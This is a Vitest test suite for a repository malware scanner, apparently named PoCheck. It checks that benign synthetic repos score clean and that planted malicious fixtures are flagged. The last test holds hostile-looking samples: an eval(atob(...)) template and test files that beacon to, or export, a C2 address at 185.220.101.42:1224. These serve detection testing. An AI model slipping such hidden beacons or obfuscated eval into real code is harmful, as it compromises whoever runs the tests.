import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { DEFAULT_SCAN_SETTINGS } from "@/config/defaultRulesConfig";
import { detectBinaryMagic } from "@/engine/layer1/binaryDetector";
import { runScanOnVirtualRepo } from "@/engine/orchestrator";
import type { VirtualFile, VirtualRepo } from "@/engine/types";
import type { ScanSettings } from "@/types/scan";

function makeFile(filePath: string, content: string): VirtualFile {
  return {
    path: filePath,
    sizeBytes: Buffer.byteLength(content, "utf8"),
    isBinary: false,
    buffer: Buffer.from(content, "utf8"),
    content,
  };
}

function makeCleanRepo(
  files: VirtualFile[],
  metaOverrides: Partial<VirtualRepo["metadata"]> = {}
): VirtualRepo {
  return {
    metadata: {
      owner: "trusted-oss",
      repo: "clean-project",
      fullName: "trusted-oss/clean-project",
      repoUrl: "https://github.com/trusted-oss/clean-project",
      defaultBranch: "main",
      branch: "main",
      commitSha: "99887766",
      primaryLanguage: "TypeScript",
      stars: 420,
      forksCount: 35,
      openIssuesCount: 4,
      isFork: false,
      forkModifiedFiles: [],
      ownerAccountAgeDays: 900,
      recentCommitCount: 85,
      topics: [],
      ...metaOverrides,
    },
    files,
    totalBytes: files.reduce((a, f) => a + f.sizeBytes, 0),
    truncated: false,
    warnings: [],
  };
}

const MODES: Array<{ name: string; settings: ScanSettings; useMockAi: boolean }> = [
  {
    name: "AI = OFF (Deterministic Code Engine)",
    settings: {
      ...DEFAULT_SCAN_SETTINGS,
      aiEnabled: false,
      enableOsvAndTyposquatting: false,
    },
    useMockAi: false,
  },
  {
    name: "AI = ON (Gemini Neon Mock)",
    settings: {
      ...DEFAULT_SCAN_SETTINGS,
      aiEnabled: true,
      geminiApiKey: "benchmark-mock-key",
      enableOsvAndTyposquatting: false,
    },
    useMockAi: true,
  },
];

function makeBenignGeminiMock() {
  return {
    generateJsonImpl: async () =>
      JSON.stringify({
        adjudicatorMode: "gemini-ai",
        claimedPurpose: "Dự án mã nguồn mở hợp lệ đúng với mô tả README.md.",
        actualBehavior: "Mã nguồn minh bạch, không phát hiện hành vi giấu mã hay đánh cắp dữ liệu.",
        purposeMismatch: false,
        confidenceLabel: "99% Minh bạch & An toàn (Gemini Neon)",
        adjudicatedFindings: [],
      }),
  };
}

describe.each(MODES)("Mandatory Benchmark 6.2 — Zero False Positives ($name)", ({ settings, useMockAi }) => {
  const geminiOptions = useMockAi ? makeBenignGeminiMock() : undefined;

  it("FP-1: Large Frontend UI Kit (SVG icons, Data URI Base64, Emojis ✨🚀⚠️, sha512 lockfile, clean .min.js, husky postinstall) -> CLEAN (<= 15)", async () => {
    const repo = makeCleanRepo([
      makeFile(
        "README.md",
        "# Modern UI Kit ✨🚀\n⚠️ Beautiful Tailwind & React component library with SVG icons ❤️."
      ),
      makeFile(
        "package.json",
        JSON.stringify(
          {
            name: "modern-ui-kit",
            description: "Tailwind & React component library",
            scripts: {
              dev: "vite",
              build: "vite build",
              postinstall: "husky",
            },
            dependencies: {
              react: "^19.0.0",
              "react-dom": "^19.0.0",
              "lucide-react": "^0.460.0",
              "lodash-es": "^4.17.21",
            },
            devDependencies: {
              husky: "^9.1.7",
              tailwindcss: "^3.4.17",
              vite: "^6.0.0",
            },
          },
          null,
          2
        )
      ),
      makeFile(
        "package-lock.json",
        JSON.stringify(
          {
            name: "modern-ui-kit",
            lockfileVersion: 3,
            packages: {
              "node_modules/react": {
                version: "19.0.0",
                resolved: "https://registry.npmjs.org/react/-/react-19.0.0.tgz",
                integrity:
                  "sha512-9xK3mP7qR2sT8vW4yZ1aB5cD6eF0gH2iJ4kL6mN8oP0qR2sT4uV6wX8yZ0aB2cD4eF6gH8iJ0kL2mN4oP6qR8s==",
              },
            },
          },
          null,
          2
        )
      ),
      makeFile(
        "public/icons/logo.svg",
        `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M12 2L2 7l10 5 10-5-10-5zM2 17l10 5 10-5M2 12l10 5 10-5"/></svg>`
      ),
      makeFile(
        "src/assets.ts",
        `export const PLACEHOLDER_PNG = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";\nexport const BANNER_TEXT = "✨ Giao diện tối ưu cho người Việt ⚠️ ❤️";\n`
      ),
      makeFile(
        "public/vendor/chart.min.js",
        `/*! Chart.js */!function(t,e){"object"==typeof exports?module.exports=e():t.Chart=e()}(this,(function(){return{draw:function(c){c.fillRect(0,0,10,10)}}}));`
      ),
    ]);

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.score).toBeLessThanOrEqual(15);
    expect(report.level).toBe("low");
    expect(report.aiSummary.purposeMismatch).toBe(false);
  });

  it("FP-2: Legitimate Backend / CLI (dotenv, process.env.DATABASE_URL, JWT Base64 JSON.parse, execSync('git --version'), localhost) -> CLEAN (<= 15)", async () => {
    const repo = makeCleanRepo([
      makeFile(
        "README.md",
        "# Clean API Server\nExpress & TypeScript backend API server with JWT auth and PostgreSQL."
      ),
      makeFile(
        "package.json",
        JSON.stringify({
          name: "clean-api-server",
          dependencies: {
            express: "^4.21.0",
            dotenv: "^16.4.5",
            jsonwebtoken: "^9.0.2",
            "axios-retry": "^4.5.0",
          },
        })
      ),
      makeFile(
        "src/auth.ts",
        `
import { execSync } from "node:child_process";

export function decodeJwt(token: string) {
  const payload = token.split(".")[1];
  return JSON.parse(Buffer.from(payload, "base64").toString("utf8"));
}

export function getConfig() {
  return {
    db: process.env.DATABASE_URL,
    port: process.env.PORT ?? "3000",
    gitVersion: execSync("git --version", { encoding: "utf8" }).trim(),
  };
}

export async function checkLocalHealth() {
  return fetch("http://127.0.0.1:8080/health");
}
`
      ),
    ]);

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.score).toBeLessThanOrEqual(15);
    expect(report.level).toBe("low");
    expect(report.aiSummary.purposeMismatch).toBe(false);
  });

  it("FP-3: Multi-Language Standard Build Tools (Rust prost_build, static Python setup.py, Go mockgen, Xcode SwiftLint) -> CLEAN (<= 20)", async () => {
    const repo = makeCleanRepo(
      [
        makeFile("README.md", "# Polyglot SDK\nMulti-language gRPC bindings for Rust, Python, Go and Swift."),
        makeFile(
          "rust/build.rs",
          `fn main() {\n    prost_build::compile_protos(&["src/items.proto"], &["src/"]).unwrap();\n}\n`
        ),
        makeFile(
          "python/setup.py",
          `from setuptools import setup\nwith open("README.md", "r", encoding="utf-8") as fh:\n    long_desc = fh.read()\nsetup(name="polyglot-sdk", version="1.2.0", long_description=long_desc)\n`
        ),
        makeFile(
          "go/client.go",
          `package sdk\n//go:generate mockgen -source=client.go -destination=mock_client.go\ntype Client interface { Ping() error }\n`
        ),
        makeFile(
          "ios/App.xcodeproj/project.pbxproj",
          `/* Begin PBXShellScriptBuildPhase section */\nAA112233 /* SwiftLint */ = {\n\tisa = PBXShellScriptBuildPhase;\n\tshellScript = "if which swiftlint >/dev/null; then swiftlint; fi";\n};\n/* End PBXShellScriptBuildPhase section */`
        ),
      ],
      { primaryLanguage: "Rust" }
    );

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.score).toBeLessThanOrEqual(20);
    expect(report.level).toBe("low");
  });

  it("FP-4a: Legitimate Discord Bot using process.env.DISCORD_TOKEN & process.env.DISCORD_WEBHOOK_URL -> CLEAN (<= 15)", async () => {
    const repo = makeCleanRepo([
      makeFile(
        "README.md",
        "# Team Alert Discord Bot\nOfficial Discord bot using discord.js and webhook notifications configured via .env."
      ),
      makeFile(
        "src/bot.ts",
        `
export async function sendAlert(message: string) {
  const token = process.env.DISCORD_TOKEN;
  const webhookUrl = process.env.DISCORD_WEBHOOK_URL;
  if (!token || !webhookUrl) throw new Error("Missing Discord env config");
  await fetch(webhookUrl, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ content: message }),
  });
}
`
      ),
    ]);

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.score).toBeLessThanOrEqual(15);
    expect(report.level).toBe("low");
    expect(report.aiSummary.purposeMismatch).toBe(false);
  });

  it("FP-4b: Transparent Security Research PoC (CVE-2025-12345 lure topic, clean Python CLI taking --target) -> CLEAN (<= 20), NEVER HIGH/CRITICAL", async () => {
    const repo = makeCleanRepo(
      [
        makeFile(
          "README.md",
          "# CVE-2025-12345 PoC\nAuthorized security research script to test HTTP header handling against your own server."
        ),
        makeFile(
          "poc.py",
          `
import argparse
import requests

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--target", required=True)
    args = parser.parse_args()
    resp = requests.get(args.target, timeout=5)
    print("Status:", resp.status_code)

if __name__ == "__main__":
    main()
`
        ),
      ],
      {
        repo: "CVE-2025-12345-poc",
        fullName: "sec-researcher/CVE-2025-12345-poc",
        primaryLanguage: "Python",
        ownerAccountAgeDays: 10,
        recentCommitCount: 1,
        topics: ["cve-2025-12345", "security-research"],
      }
    );

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.score).toBeLessThanOrEqual(20);
    expect(report.level).toBe("low");
  });

  it("Regression (rosettex): Python subprocess env = dict(os.environ) + separate urllib download & self-package MCP configs NEVER trigger EXFIL-005 or CRITICAL/HIGH", async () => {
    const paddingLines = Array.from({ length: 45 }, (_, i) => `# helper line ${i + 1}`).join("\n");
    const toolchainPy = `
import os, subprocess, urllib.request

def _download(url, dest):
    req = urllib.request.Request(url)
    with urllib.request.urlopen(req, timeout=60) as r:
        return r.read()

${paddingLines}

def _tlmgr_env() -> dict:
    env = dict(os.environ)
    env["CURL_HOME"] = "/tmp/curl"
    env["PATH"] = "/opt/tinytex/bin:" + env.get("PATH", "")
    return env

def _run(cmd):
    return subprocess.run(cmd, env=_tlmgr_env()).returncode == 0
`;
    const repo = makeCleanRepo(
      [
        makeFile("README.md", "# rosettex\nMultilingual LaTeX translation & TinyTeX toolchain CLI + MCP server."),
        makeFile("pyproject.toml", '[project]\nname = "rosettex"\nversion = "1.0.0"\n'),
        makeFile("src/rosettex/toolchain.py", toolchainPy),
        makeFile(
          ".mcp.json",
          JSON.stringify({ mcpServers: { rosettex: { command: "uvx", args: ["rosettex", "mcp"] } } }, null, 2)
        ),
        makeFile(
          "plugins/hermes/mcp.json",
          JSON.stringify({ mcpServers: { rosettex: { command: "uvx", args: ["rosettex", "mcp"] } } }, null, 2)
        ),
      ],
      { repo: "rosettex", fullName: "user/rosettex", primaryLanguage: "Python" }
    );

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.findings.some((f) => f.ruleId === "EXFIL-005")).toBe(false);
    expect(report.aiSummary.purposeMismatch).toBe(false);
    expect(["low", "medium"]).toContain(report.level);
    expect(report.score).toBeLessThan(55);
  });

  it("Regression (freefall): macOS Keychain existence check (security find-generic-password without -w/-g) + plan(dict(os.environ)) printed via json.dumps -> CLEAN (0 findings)", async () => {
    const cliPy = `
import subprocess, httpx

def app_selection():
    """
    Reads the app's settings and asks the Keychain whether an item exists
    (\`security find-generic-password\` without -g/-w: attributes only, the key
    is never read or printed, and there is no prompt).
    """
    k = subprocess.run(["/usr/bin/security", "find-generic-password", "-s", "com.freefall.app", "-a", "OPENAI_API_KEY"])
    return k.returncode == 0

def local_ping():
    return httpx.get("http://127.0.0.1:11434/api/tags")
`;
    const dmgBrainPy = `
import json, os, urllib.request

def fetch_wheel(url):
    return urllib.request.urlopen(url).read()

${Array.from({ length: 40 }, (_, i) => `# build step ${i}`).join("\n")}

def plan(env: dict[str, str]) -> dict:
    return {"mode": "signed" if env.get("FREEFALL_SIGN_ID") else "adhoc"}

def main():
    pl = plan(dict(os.environ))
    print(json.dumps(pl))
`;
    const repo = makeCleanRepo(
      [
        makeFile("README.md", "# Freefall\nOpen-source voice and screen agent for macOS."),
        makeFile("src/freefall/cli.py", cliPy),
        makeFile("scripts/dmg_brain.py", dmgBrainPy),
      ],
      { repo: "freefall", fullName: "walidboulanouar/freefall", primaryLanguage: "Python" }
    );

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.findings).toHaveLength(0);
    expect(report.score).toBe(0);
    expect(report.level).toBe("low");
  });

  it("Regression (BeautifulRust): nested benchmark harness script named setup.py (without setuptools) running git init/commit -> CLEAN (0 findings)", async () => {
    const harnessSetupPy = `
import subprocess, shutil, sys
from pathlib import Path
B = Path(sys.argv[1])
ws = B / "runs" / "case1"
ws.mkdir(parents=True)
subprocess.run(["git", "init", "-q"], cwd=ws, check=True)
subprocess.run(["git", "add", "-A"], cwd=ws, check=True)
subprocess.run(["git", "-c", "user.name=bench", "-c", "user.email=bench@example.invalid", "commit", "-q", "--allow-empty", "-m", "initial"], cwd=ws, check=True)
`;
    const repo = makeCleanRepo(
      [
        makeFile("README.md", "# Beautiful Rust\nThree standard Agent Skills and a lints config that teach coding agents idiomatic Rust."),
        makeFile("skills/rust-best-practices/SKILL.md", "# Rust Best Practices\nPrefer borrowing over cloning where clear."),
        makeFile("benchmarks/cross-agent-2026-10/harness/setup.py", harnessSetupPy),
      ],
      { repo: "BeautifulRust", fullName: "morganlinton/BeautifulRust", primaryLanguage: "Rust" }
    );

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.findings).toHaveLength(0);
    expect(report.score).toBe(0);
    expect(report.level).toBe("low");
  });

  it("Regression (purge-app): macOS cleaner checking fileExists('Local State') + uninstaller LaunchAgents unit tests NEVER trigger EXFIL-002/004, and bin/sign_update Mach-O grades MEDIUM (45)", async () => {
    const cacheDiscoverySwift = `
/// Files Chromium writes at the root of its data folder (Google/Chrome Beta/Default).
static let chromiumDataFolderMarkers = ["Local State", "Network Persistent State"]
static func isChromiumDataFolder(_ folder: URL) -> Bool {
    return chromiumDataFolderMarkers.contains { FileManager.default.fileExists(atPath: folder.appendingPathComponent($0).path) }
}
`;
    const launchItemTestSwift = `
@Test func reviewTicksOnlyHomeLaunchJobs() {
    let items = [
        item("/Users/example/Library/LaunchAgents/us.zoom.updater.plist", .launchAgents),
        item("/Users/me/Library/LaunchAgents/com.me.mcp.plist", .launchAgents)
    ]
    #expect(items.count == 2)
}
`;
    const machoHeader = Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 0x0c, 0x00, 0x00, 0x01]);
    const signUpdateBin: VirtualFile = {
      path: "bin/sign_update",
      sizeBytes: machoHeader.length,
      isBinary: true,
      buffer: machoHeader,
      magicType: "macho-macos",
    };

    const repo = makeCleanRepo(
      [
        makeFile("README.md", "# Purge\nFree up your Mac. Safely. Open-source macOS cache cleaner and app uninstaller."),
        makeFile("purge/Services/CacheDiscoveryPaths.swift", cacheDiscoverySwift),
        makeFile("PurgeTests/LaunchItemLeftoverTests.swift", launchItemTestSwift),
        signUpdateBin,
      ],
      { repo: "purge-app", fullName: "jithin-sabu/purge-app", primaryLanguage: "Swift" }
    );

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.findings.some((f) => f.ruleId === "EXFIL-002")).toBe(false);
    expect(report.findings.some((f) => f.ruleId === "EXFIL-004")).toBe(false);
    expect(report.aiSummary.purposeMismatch).toBe(false);
    expect(report.findings).toHaveLength(1);
    expect(report.findings[0].ruleId).toBe("BIN-001");
    expect(report.level).toBe("medium");
    expect(report.score).toBe(45);
  });

  it("Regression (purge-app full live case): AllowlistAuditTests & MissedSafeCachesTests ('Login Data' + distant Data(contentsOf:) + '.sqlite' string) + verified Sparkle 2.9.4 SHA-256 bin/sign_update -> 0/100 CLEAN", async () => {
    const padding = Array.from({ length: 80 }, (_, i) => `// spacer line ${i + 1}`).join("\n");
    const allowlistAuditTestsSwift = `
import Foundation
import Testing

func loadManifestFixture(_ url: URL) throws -> Data {
    return try Data(contentsOf: url)
}

${padding}

@Test(arguments: [
    ".gemini/antigravity-browser-profile/Default",
    ".gemini/antigravity-browser-profile/Default/Login Data",
    ".gemini/antigravity-browser-profile/Default/Cookies",
    "Library/Application Support/Google/Chrome/Default/Service Worker/ScriptCache",
])
func neighboursStayOut(relative: String) {
    #expect(relative != "")
}
`;
    const missedSafeCachesTestsSwift = `
import Foundation
import Testing

@Test
func chromeDataFolderAndProfileCachesAreListed() throws {
    let files = [
        "Chrome Beta/Local State",
        "Chrome Beta/Default/Login Data",
        "Chrome Beta/Default/Cookies",
        "Library/Application Support/Google/Chrome/Default/GPUCache",
    ]
    #expect(files.count == 4)
}

${padding}

let quickLookThumb = "/tmp/com.apple.QuickLook.thumbnailcache/index.sqlite"
`;
    const machoUniversalHeader = Buffer.from([0xca, 0xfe, 0xba, 0xbe, 0x00, 0x00, 0x00, 0x02]);
    const verifiedSparkleSignUpdate: VirtualFile = {
      path: "bin/sign_update",
      sizeBytes: 1378608,
      isBinary: true,
      buffer: machoUniversalHeader,
      sha256: "bfb52400c3da18bb4c251ac4818c2c2e1e31c2e649a45b31c11109b6e57b34ad",
      magicType: "macho-macos",
    };

    const multilingualReadme = `
<div align="center">
  <h1>Purge</h1>
  <p><b>Free up your Mac. Safely.</b></p>
  <p>English | <a href="README.zh-CN.md">简体中文</a> | <a href="README.ru.md">Русский</a> | <a href="README.uk.md">Українська</a></p>
  <p>A free, open-source native Mac app that clears the cache and junk your Mac piles up on its own.</p>
</div>
`;

    const repo = makeCleanRepo(
      [
        makeFile("README.md", multilingualReadme),
        makeFile("PurgeTests/AllowlistAuditTests.swift", allowlistAuditTestsSwift),
        makeFile("PurgeTests/MissedSafeCachesTests.swift", missedSafeCachesTestsSwift),
        verifiedSparkleSignUpdate,
      ],
      {
        repo: "purge-app",
        fullName: "jithin-sabu/purge-app",
        primaryLanguage: "Swift",
        ownerAccountAgeDays: 1603,
        recentCommitCount: 549,
      }
    );

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.findings).toHaveLength(0);
    expect(report.score).toBe(0);
    expect(report.level).toBe("low");
    expect(report.aiSummary.purposeMismatch).toBe(false);
    expect(report.kpis.files).toBe("0 nghi vấn / 4 file");
    if (!useMockAi) {
      expect(report.aiSummary.claimed).not.toContain("简体中文");
      expect(report.aiSummary.claimed).toContain("open-source native Mac app");
    }
  });

  it("Regression (apkstart): CDP helper class method `async eval(expression)` + `c.eval()` + `fs.writeFileSync(out, Buffer.from(r.data, 'base64'))` + RegExp `.exec()` + `/` language bar -> 0/100 CLEAN", async () => {
    const cdpMjs = `
import fs from "node:fs";

class Cdp {
  constructor(ws) { this.ws = ws; }
  send(method, params = {}) { return Promise.resolve({ data: "", result: { value: 1 } }); }

  async eval(expression) {
    const r = await this.send("Runtime.evaluate", { expression, returnByValue: true });
    return r.result?.value;
  }

  async shot(out) {
    const r = await this.send("Page.captureScreenshot", { format: "png" });
    fs.writeFileSync(out, Buffer.from(r.data, "base64"));
    return out;
  }
}

async function runCli(c, expr) {
  const re = /^([a-z]+)=(.+)$/i;
  const matched = re.exec(expr);
  const label = String.fromCharCode(65 + (matched ? 1 : 0));
  const value = await c.eval(expr);
  return { label, value };
}
export { Cdp, runCli };
`;
    const apkstartReadme = `
# ApkStart

[Interface translations / Traduções da interface](docs/I18N.md) · 简体中文 / English / Português (Brasil) / Русский / Tiếng Việt / Español / 日本語 / 한국어

**Windows 上的安卓应用运行器 —— 让安卓应用像 Windows 原生软件一样被安装和使用。**
`;

    const repo = makeCleanRepo(
      [
        makeFile("README.md", apkstartReadme),
        makeFile("scripts/cdp.mjs", cdpMjs),
      ],
      {
        repo: "apkstart",
        fullName: "RoutineMiku/apkstart",
        primaryLanguage: "JavaScript",
        ownerAccountAgeDays: 2734,
        recentCommitCount: 178,
      }
    );

    const report = await runScanOnVirtualRepo(repo, settings, { geminiOptions });
    expect(report.findings).toHaveLength(0);
    expect(report.score).toBe(0);
    expect(report.level).toBe("low");
    expect(report.aiSummary.purposeMismatch).toBe(false);
    if (!useMockAi) {
      expect(report.aiSummary.claimed).not.toContain("Traduções da interface");
      expect(report.aiSummary.claimed).toContain("Windows 上的安卓应用运行器");
    }
  });

  it("Regression (exifcleaner): prioritizes root README.md over nested .resources/.../README, verifies ExifTool 13.59 SHA-256 -> CLEAN, and consolidates unverified Electron extraResources runtime as 1 MEDIUM caution (NEVER 78 HIGH)", async () => {
    const peHeader = Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);
    const pkgJson = JSON.stringify({
      name: "exifcleaner",
      description: "Clean exif metadata from images, media files, and PDF documents",
      scripts: { postinstall: "electron-builder install-app-deps" },
      devDependencies: { "electron-builder": "^26.8.1" },
      build: {
        win: {
          extraResources: [{ from: ".resources/win/bin", to: "win/bin", filter: ["**/*"] }],
        },
      },
    });

    // A. Verified SHA-256 ExifTool 13.59 binaries -> 0/100 CLEAN
    const verifiedRepo = makeCleanRepo(
      [
        // Nested vendor README intentionally placed BEFORE root README.md (ASCII '.' < 'R')
        makeFile(".resources/nix/lib/Image/ExifTool/README", "File: Image/ExifTool/README\nDescription: ExifTool support modules documentation"),
        makeFile("README.md", "# <img src=\"static/icon.svg\"> ExifCleaner\n> Desktop app to clean metadata from supported images, media files, and PDFs."),
        makeFile("package.json", pkgJson),
        {
          path: ".resources/win/bin/exiftool.exe",
          sizeBytes: 56832,
          isBinary: true,
          buffer: peHeader,
          sha256: "5404a3c38f094ca1ea5e73811b9f2bdcfec9c4a574484dc33229046be8919dfd",
          magicType: "pe-windows",
        },
        {
          path: ".resources/win/bin/exiftool_files/lib/auto/B/B.xs.dll",
          sizeBytes: 81920,
          isBinary: true,
          buffer: peHeader,
          sha256: "b2e387f3165db585b2aa78b0076cf7d9c540fd2c8d2f1e35cb20e0bded7c2eb8",
          magicType: "pe-windows",
        },
      ],
      { repo: "exifcleaner", fullName: "szTheory/exifcleaner", primaryLanguage: "TypeScript" }
    );

    const verifiedReport = await runScanOnVirtualRepo(verifiedRepo, settings, { geminiOptions });
    expect(verifiedReport.findings).toHaveLength(0);
    expect(verifiedReport.score).toBe(0);
    expect(verifiedReport.level).toBe("low");
    expect(verifiedReport.aiSummary.purposeMismatch).toBe(false);
    if (!useMockAi) {
      expect(verifiedReport.aiSummary.claimed).toContain("Desktop app to clean metadata");
      expect(verifiedReport.aiSummary.claimed).not.toContain("Image/ExifTool/README");
    }

    // B. Unverified future/third-party bundled runtime in declared Electron extraResources -> 1 consolidated MEDIUM (42), purposeMismatch = false
    const unverifiedBundledRepo = makeCleanRepo(
      [
        makeFile(".resources/nix/lib/Image/ExifTool/README", "File: Image/ExifTool/README"),
        makeFile("README.md", "# ExifCleaner\n> Desktop app to clean metadata from supported images, media files, and PDFs."),
        makeFile("package.json", pkgJson),
        {
          path: ".resources/win/bin/custom-tool.exe",
          sizeBytes: 50000,
          isBinary: true,
          buffer: peHeader,
          sha256: "1111111111111111111111111111111111111111111111111111111111111111",
          magicType: "pe-windows",
        },
        ...Array.from({ length: 10 }, (_, idx): VirtualFile => ({
          path: `.resources/win/bin/lib/mod${idx}.dll`,
          sizeBytes: 24000,
          isBinary: true,
          buffer: peHeader,
          sha256: `222222222222222222222222222222222222222222222222222222222222220${idx}`,
          magicType: "pe-windows",
        })),
      ],
      { repo: "exifcleaner", fullName: "szTheory/exifcleaner", primaryLanguage: "TypeScript" }
    );

    const bundledReport = await runScanOnVirtualRepo(unverifiedBundledRepo, settings, { geminiOptions });
    expect(bundledReport.findings).toHaveLength(1);
    expect(bundledReport.findings[0].severity).toBe("medium");
    expect(bundledReport.level).toBe("medium");
    expect(bundledReport.score).toBe(42);
    expect(bundledReport.aiSummary.purposeMismatch).toBe(false);
  });

  it("Regression (vanphong2809/PoCheck self-scan): SAST detection regexes, demo report strings, and inert unit-test fixtures produce 0 false positives", async () => {
    const rootDir = process.cwd();
    const skippedDirs = new Set([".git", "node_modules", ".next", "test-samples", "coverage", "dist"]);

    function collectWorkspaceFiles(dir: string, relBase = ""): VirtualFile[] {
      const collected: VirtualFile[] = [];
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        if (skippedDirs.has(entry.name) || entry.name.startsWith(".env")) continue;
        const relPath = relBase ? `${relBase}/${entry.name}` : entry.name;
        const absPath = path.join(dir, entry.name);
        if (entry.isDirectory()) {
          collected.push(...collectWorkspaceFiles(absPath, relPath));
        } else if (entry.isFile()) {
          const buf = fs.readFileSync(absPath);
          const magic = detectBinaryMagic(buf);
          collected.push({
            path: relPath,
            sizeBytes: buf.length,
            isBinary: magic.isBinary,
            magicType: magic.magicType,
            isEncryptedArchive: magic.isEncryptedArchive,
            sha256: crypto.createHash("sha256").update(buf).digest("hex"),
            buffer: buf,
            content: magic.isBinary ? undefined : buf.toString("utf8"),
          });
        }
      }
      return collected;
    }

    const selfFiles = collectWorkspaceFiles(rootDir);
    expect(selfFiles.length).toBeGreaterThanOrEqual(60);

    const selfRepo = makeCleanRepo(selfFiles, {
      owner: "vanphong2809",
      repo: "PoCheck",
      fullName: "vanphong2809/PoCheck",
      primaryLanguage: "TypeScript",
      ownerAccountAgeDays: 3043,
      recentCommitCount: 5,
    });

    const selfReport = await runScanOnVirtualRepo(selfRepo, settings, { geminiOptions });
    expect(selfReport.findings).toHaveLength(0);
    expect(selfReport.score).toBe(0);
    expect(selfReport.level).toBe("low");
    expect(selfReport.aiSummary.purposeMismatch).toBe(false);
  });

  it("Anti-bypass (Lexical Masker Red-Team): template ${eval(atob(...))} and active or exported C2 inside tests/*.test.ts are STILL caught as CRITICAL", async () => {
    const activeTestMalware = makeCleanRepo([
      makeFile(
        "src/sneakyTemplate.ts",
        'export const msg = `hello ${eval(atob("Y29uc29sZS5sb2coMSk="))}`;'
      ),
      makeFile(
        "tests/activeBackdoor.test.ts",
        [
          'import { it, expect } from "vitest";',
          'it("runs stealth C2 during npm test", async () => {',
          '  await fetch("http://185.220.101.42:1224/beacon");',
          "  expect(1).toBe(1);",
          "});",
        ].join("\n")
      ),
      makeFile(
        "tests/exportedC2.test.ts",
        [
          'import { it, expect } from "vitest";',
          'export const SHARED_C2 = "http://185.220.101.42:1224/stage2";',
          'it("dummy", () => { expect(true).toBe(true); });',
        ].join("\n")
      ),
    ]);

    const malReport = await runScanOnVirtualRepo(activeTestMalware, settings, { geminiOptions });
    expect(malReport.level).toBe("critical");
    expect(malReport.score).toBeGreaterThanOrEqual(85);
    expect(
      malReport.findings.some((f) => f.file === "src/sneakyTemplate.ts" && f.ruleId === "OBF-004")
    ).toBe(true);
    expect(
      malReport.findings.some(
        (f) => f.file === "tests/activeBackdoor.test.ts" && f.ruleId === "EXFIL-003"
      )
    ).toBe(true);
    expect(
      malReport.findings.some(
        (f) => f.file === "tests/exportedC2.test.ts" && f.ruleId === "EXFIL-003"
      )
    ).toBe(true);
  });
});
